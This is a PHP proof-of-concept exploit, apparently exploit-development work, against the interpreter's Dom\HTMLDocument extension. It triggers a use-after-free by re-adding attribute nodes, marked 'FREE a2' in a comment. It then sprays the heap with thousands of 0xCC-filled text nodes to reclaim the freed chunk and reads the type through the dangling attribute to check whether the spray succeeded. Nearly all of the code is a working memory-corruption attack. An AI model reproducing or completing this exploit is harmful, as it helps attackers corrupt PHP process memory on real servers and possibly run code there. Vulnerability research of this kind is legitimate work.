<?php
error_reporting(0);
register_shutdown_function(function(){ exit(0); });

$dom1 = Dom\HTMLDocument::createEmpty();
$a1 = $dom1->createAttribute("my-attribute");
$c = $dom1->appendChild($dom1->createElement("container"));
$a2 = $dom1->createAttribute("my-attribute");
$a4 = $dom1->createAttributeNS("urn:a", "my-attribute");
$c->setAttributeNode($a1);
$c->setAttributeNode($a4);
@$c->setAttributeNode($a2);
@$c->setAttributeNode($a1);  // FREE a2

// Spray IMMEDIATELY — just str_repeat to make 95-byte strings via createTextNode
// But first, let's check: what if something consumed the tcache entry?
// Let's also try spraying with plain xmlTextNode content
$base = str_repeat("\xCC", 95);  // easily recognizable pattern

$spray = [];
for ($i = 0; $i < 4000; $i++) {
    $spray[] = $dom1->createTextNode($base);
}

// Read nodeType (at offset 8) — if spray worked, should be 0xCCCCCCCC = 3435973836
// Read nodeValue's underlying type confusion
$type = @$a2->nodeType;
echo "type=$type\n";

// If type == 0xCCCCCCCC (or close), spray worked
if ($type == 2) {
    echo "SPRAY FAILED (type still XML_ATTRIBUTE_NODE)\n";
} elseif ($type < 100) {
    echo "SPRAY MAYBE (type=$type, could be tcache metadata)\n";
} else {
    echo "SPRAY LIKELY WORKED or tcache metadata (type=$type)\n";
}

gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];
$GLOBALS['_ca'][] = $spray;
